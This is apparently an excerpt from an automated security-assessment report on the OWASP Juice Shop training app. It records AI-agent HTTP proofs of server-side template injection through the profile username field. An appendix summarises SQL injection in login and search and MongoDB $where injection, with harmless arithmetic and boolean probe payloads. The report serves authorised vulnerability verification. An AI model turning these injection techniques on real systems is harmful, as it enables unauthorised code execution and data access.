⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{8037*1557/*vrf44058c9d*/}
input, decoded: username=#{8037*1557/*vrf44058c9d*/}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B8037%2A1557%2F%2Avrf44058c9d%2A%2F%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5126 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5114 → 5126 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12513609⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{8037+1557/*vrf44058c9d*/}
input, decoded: username=#{8037+1557/*vrf44058c9d*/}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B8037%2B1557%2F%2Avrf44058c9d%2A%2F%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5122 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5114 → 5122 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9594⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 59** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{8037*1558/*vrf44058c9d*/}
input, decoded: username=#{8037*1558/*vrf44058c9d*/}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B8037%2A1558%2F%2Avrf44058c9d%2A%2F%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5126 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5114 → 5126 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12521646⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 61** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{8037+1558/*vrf44058c9d*/}
input, decoded: username=#{8037+1558/*vrf44058c9d*/}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B8037%2B1558%2F%2Avrf44058c9d%2A%2F%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5122 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5114 → 5122 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦9595⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 53 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5114 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5126 B · 200, 5122 B

the agent said: "username field is wrapped in #{...} and passed to eval() in routes/userProfile.ts:90 when usernameXssChallenge is enabled; harmless arithmetic placed inside should be evaluated server-side and reflected in the profile page username display instead of being treated as literal text."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har` · [test details](#details-t-035)

<a id="t-073"></a>
#### 🟥 T-073 · Pug template compilation of user-controlled username — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-1336 · injection | not-reviewed | 2026-12-22 23:56 UTC | [F-073](../assessment/appsec-assessment-juice-shop-standard.html#t-073) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 45, 55: 302; baseline input, read with /profile, steps 46, 56: 200; true condition, steps 47, 51, 57, 61: 302, the same answer; true condition, read with /profile, steps 48, 52, 58, 62: its result returned; false condition, steps 49, 53, 59, 63: 302, the same answer; false condition, read with /profile, steps 50, 54, 60, 64: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5128 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5126 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5128 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 5126 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 200, 5131 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| 21 | `GET /profile` | account-1 | 200, 5129 bytes |
| 22 | `POST /profile` | account-1 | 302, 30 bytes |
| 23 | `GET /profile` | account-1 | 500, 1042 bytes |
| 24 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-073-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 47, which is not an exact quote from its recorded answer; the excerpt of step 49, which is not an exact quote from its recorded answer. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64.

```text
Test agent's account: The attacker submits an arithmetic expression inside #{...} as their username; the server evaluates it server-side and reflects the computed result (not the literal expression) back in the profile page, confirming eval()-based SSTI.
```

**Normal request · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to a literal, non-expression value
```

```http
POST /profile HTTP/1.1

{"username":"vrf253d6130_user"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Normal request · step 46** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Baseline: GET profile shows literal username unevaluated
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: POST /profile with username containing expression #{5706*7790}
⟦vrf253d6130#{5706*7790}⟧: Attacker-controlled username with Pug multiplication expression
```

```http
POST /profile HTTP/1.1

{"username":"⟦vrf253d6130#{5706*7790}⟧"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5134 bytes

```text
Test agent: GET /profile reflects evaluated product 44449740, not literal expression
Verifier's observation: its result returned
⟦\vrf253d613044449740⟧: Server-evaluated product reflected in page, not literal
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrf253d613044449740⟧
```

**Attack · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: POST /profile with expression #{5706+7790}
```

```http
POST /profile HTTP/1.1

{"username":"vrf253d6130#{5706+7790}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 50** · `GET /profile` as account-1 → 200, 5131 bytes

```text
Test agent: GET /profile reflects evaluated sum 13496, changing with operator
Verifier's observation: its result returned
⟦\vrf253d613013496⟧: Server-evaluated sum confirms live evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦\vrf253d613013496⟧
```

**Normal request · step 55** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130_user⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 56** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5124 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706*7791⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦44455446⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706+7791⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5131 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5131 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦13497⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 57** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706*7790⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦44449740⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 59** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706+7790⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5131 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5131 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦13496⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 61** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706*7791⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦44455446⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 63** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 45: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrf253d6130#{5706+7791⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 64** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5131 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 46: same status 200; the answer differs (5124 → 5131 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf253d6130⟦13497⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5124 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5134 B · 200, 5131 B

the agent said: "The username field is eval()'d server-side when it matches /#{(.*)}/ before pug.compile, so updating username to 'vrf253d6130#{<expr>}' via POST /profile then viewing GET /profile should show the evaluated arithmetic result reflected in the profile page instead of the literal expression."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-073-exchanges.json`, `evidence/T-073-poc.har` · [test details](#details-t-073)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-005"></a>
<details>
<summary>T-005 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a SQL LIKE clause; a UNION SELECT injection via a closing
    quote/paren can read arbitrary data via a marker in the returned product JSON.
- step: 20
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Concluded by the Verifier: confirmed from steps 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14; the test ended without a verdict from the test agent (stopped: action repetition allowance exhausted; no further execution).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-005 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-005: evidence review</summary>

#### Evidence review

Stopped after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence review stopped: foreign variant.

Open issues:
- variant-001: The HTTP proof of concept was composed by the Verifier because the test agent composed no presentation.
```

</details>

<a id="details-t-013"></a>
<details>
<summary>T-013 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the email field of POST /rest/user/login shows a stable boolean split: an unbalanced single-quote causes a SQL engine error (500, engine_error=true) while the balanced/escaped counterpart does not (401, engine_error=false), reproduced twice. This confirms the email value is concatenated unescaped into the raw SQL query at routes/login.ts:34, giving an attacker control over the WHERE clause (e.g. to close the literal and comment out the password check), matching the finding's described mechanism for unauthenticated SQL injection in the login lookup.
```

**Other observations** (not verified)

```text
A login-bypass auth_artifact proof could not be run because no operator-declared auth_checks protected resource was provided for this variant; verdict rests on the confirmed engine-error boolean split evidencing the injection primitive.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-013 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-013: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/products/:id/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/products/:id/reviews
  hypothesis: The id path parameter is concatenated unsanitized into a MongoDB $where JS predicate (this.product
    == <id>), so injecting always-true/always-false JS predicates changes whether the reviews array is empty.
- step: 10
  path: /rest/products/:id/reviews
  hypothesis: The id path parameter is concatenated unsanitized into a MongoDB $where JS predicate (this.product
    == <id>) without quoting, so injecting always-true/always-false JS predicates changes whether the reviews array
    is empty.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unquoted into a MongoDB $where JS predicate in GET /rest/products/:id/reviews. Injecting true-valued JS predicates (e.g. 1 && (774940===774940)) returns the same non-empty reviews list as baseline, while false-valued predicates (e.g. 1 && (774940===781301)) return an empty list, repeated twice across two independent predicate pairs with stable classing. This proves attacker-controlled JavaScript predicate evaluation in the $where sink.
```

#### Technical QA

